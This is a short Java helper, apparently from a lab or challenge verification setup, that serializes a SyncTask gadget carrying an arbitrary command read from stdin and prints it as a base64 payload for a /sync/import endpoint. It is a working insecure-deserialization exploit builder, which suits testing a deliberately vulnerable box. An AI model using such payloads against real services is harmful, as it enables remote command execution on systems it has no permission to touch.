import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.util.Base64;

/**
 * Constructs a real, byte-for-byte-correct serialized SyncTask gadget
 * (see docker/app/src/SyncTask.java) carrying a chosen postImportCommand,
 * and prints it as base64 -- exactly the payload /sync/import expects.
 *
 * Compiled together with a copy of the box's own real SyncTask.java
 * (same file, same serialVersionUID, same package -- the default
 * package, since neither class declares one), not a guessed/reversed
 * class layout. The command itself arrives over stdin rather than as
 * an argv entry, so verify.sh never has to shell-escape an arbitrary
 * shell command through to a Java string literal.
 */
public class Serialize {
    public static void main(String[] args) throws Exception {
        String cmd = new String(System.in.readAllBytes(), "UTF-8");
        SyncTask t = new SyncTask();
        t.taskName = "verify";
        t.postImportCommand = cmd;
        ByteArrayOutputStream buf = new ByteArrayOutputStream();
        try (ObjectOutputStream oos = new ObjectOutputStream(buf)) {
            oos.writeObject(t);
        }
        System.out.print(Base64.getEncoder().encodeToString(buf.toByteArray()));
    }
}
